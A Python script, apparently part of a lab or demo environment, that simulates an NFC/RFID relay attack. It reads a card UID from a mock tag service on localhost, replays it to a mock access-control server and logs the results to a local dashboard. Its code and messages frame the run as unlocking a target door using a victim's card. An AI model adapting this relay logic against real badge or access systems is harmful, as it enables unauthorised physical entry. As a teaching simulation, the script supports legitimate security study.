#!/usr/bin/env python3
"""Relay Attack — Proxy 2 chiều giữa tag thật và reader mục tiêu"""

import socket
import json
import threading
import time
import requests
from colorama import Fore, init

init(autoreset=True)

TAG_HOST = '127.0.0.1'
TAG_PORT = 6001

AC_HOST = '127.0.0.1'
AC_PORT = 7001

DASHBOARD_URL = 'http://127.0.0.1:8080/api/log'

RELAY_LOG = []


def send_dashboard_log(event_type, level, message, uid=None, extra=None):
    try:
        payload = {
            'type': event_type,
            'level': level,
            'message': message,
            'uid': uid,
            'extra': extra or {},
            'timestamp': time.time()
        }
        requests.post(DASHBOARD_URL, json=payload, timeout=1)
    except Exception:
        pass


def proxy_tag_side() -> dict:
    """Đặt gần nạn nhân — lấy UID từ thẻ hợp lệ"""
    s = socket.socket()
    s.settimeout(3)
    s.connect((TAG_HOST, TAG_PORT))
    s.send(json.dumps({'cmd': 'QUERY'}).encode())
    resp = json.loads(s.recv(512).decode())
    s.close()
    return resp


def proxy_reader_side(uid: str) -> dict:
    """Đặt gần cửa — chuyển UID tới AC Server"""
    s = socket.socket()
    s.settimeout(3)
    s.connect((AC_HOST, AC_PORT))
    s.send(json.dumps({
        'cmd': 'AUTH',
        'uid': uid,
        'timestamp': time.time()
    }).encode())
    resp = json.loads(s.recv(512).decode())
    s.close()
    return resp


def relay_loop(rounds=3):
    print(f'{Fore.RED}=== NFC/RFID Relay Attack ===')
    print(f'{Fore.RED}Proxy-Tag  @ Location A (near victim card)')
    print(f'{Fore.RED}Proxy-Reader @ Location B (near target door)\n')

    send_dashboard_log(
        event_type='relay_started',
        level='warning',
        message='RELAY ATTACK started: proxy between victim card and target door',
        extra={
            'tag_side': f'{TAG_HOST}:{TAG_PORT}',
            'reader_side': f'{AC_HOST}:{AC_PORT}',
            'rounds': rounds
        }
    )

    for i in range(rounds):
        print(f'{Fore.YELLOW}[RELAY] Round {i + 1}:')

        send_dashboard_log(
            event_type='relay_forwarded',
            level='warning',
            message=f'RELAY round {i + 1} started',
            extra={
                'round': i + 1,
                'total_rounds': rounds
            }
        )

        t0 = time.time()

        tag_resp = proxy_tag_side()
        uid = tag_resp.get('uid', '')

        latency_sniff = (time.time() - t0) * 1000

        print(f'  [A] Captured UID={uid} (latency={latency_sniff:.1f}ms)')

        send_dashboard_log(
            event_type='relay_forwarded',
            level='warning',
            message=f'RELAY captured UID from victim side: UID={uid}',
            uid=uid,
            extra={
                'round': i + 1,
                'phase': 'proxy_tag_side',
                'latency_sniff_ms': round(latency_sniff, 1),
                'tag_response': tag_resp
            }
        )

        t1 = time.time()

        ac_resp = proxy_reader_side(uid)

        latency_relay = (time.time() - t1) * 1000
        total_latency = (time.time() - t0) * 1000

        status = ac_resp.get('status', '?')
        color = Fore.GREEN if status == 'GRANTED' else Fore.RED

        print(f'  [B] AC Response: {color}{status}{Fore.WHITE} owner={ac_resp.get("owner", "?")}')
        print(f'  [*] Total relay latency: {total_latency:.1f}ms')

        RELAY_LOG.append({
            'uid': uid,
            'result': status,
            'latency_ms': round(total_latency, 1)
        })

        if status == 'GRANTED':
            send_dashboard_log(
                event_type='relay_success',
                level='warning',
                message=f'RELAY SUCCESS: UID={uid} accepted by Access Control',
                uid=uid,
                extra={
                    'round': i + 1,
                    'result': status,
                    'owner': ac_resp.get('owner'),
                    'latency_sniff_ms': round(latency_sniff, 1),
                    'latency_relay_ms': round(latency_relay, 1),
                    'total_latency_ms': round(total_latency, 1),
                    'ac_response': ac_resp
                }
            )
        else:
            send_dashboard_log(
                event_type='relay_forwarded',
                level='warning',
                message=f'RELAY attempt denied: UID={uid}, status={status}',
                uid=uid,
                extra={
                    'round': i + 1,
                    'result': status,
                    'latency_sniff_ms': round(latency_sniff, 1),
                    'latency_relay_ms': round(latency_relay, 1),
                    'total_latency_ms': round(total_latency, 1),
                    'ac_response': ac_resp
                }
            )

        time.sleep(1)

    opened_count = len([x for x in RELAY_LOG if x["result"] == "GRANTED"])

    print(f'\n{Fore.RED}[RELAY] Summary: {opened_count} doors opened via relay')

    send_dashboard_log(
        event_type='relay_success' if opened_count > 0 else 'relay_forwarded',
        level='warning',
        message=f'RELAY ATTACK completed: {opened_count} doors opened via relay',
        extra={
            'opened_count': opened_count,
            'rounds': rounds,
            'relay_log': RELAY_LOG
        }
    )


if __name__ == '__main__':
    relay_loop()
    
    
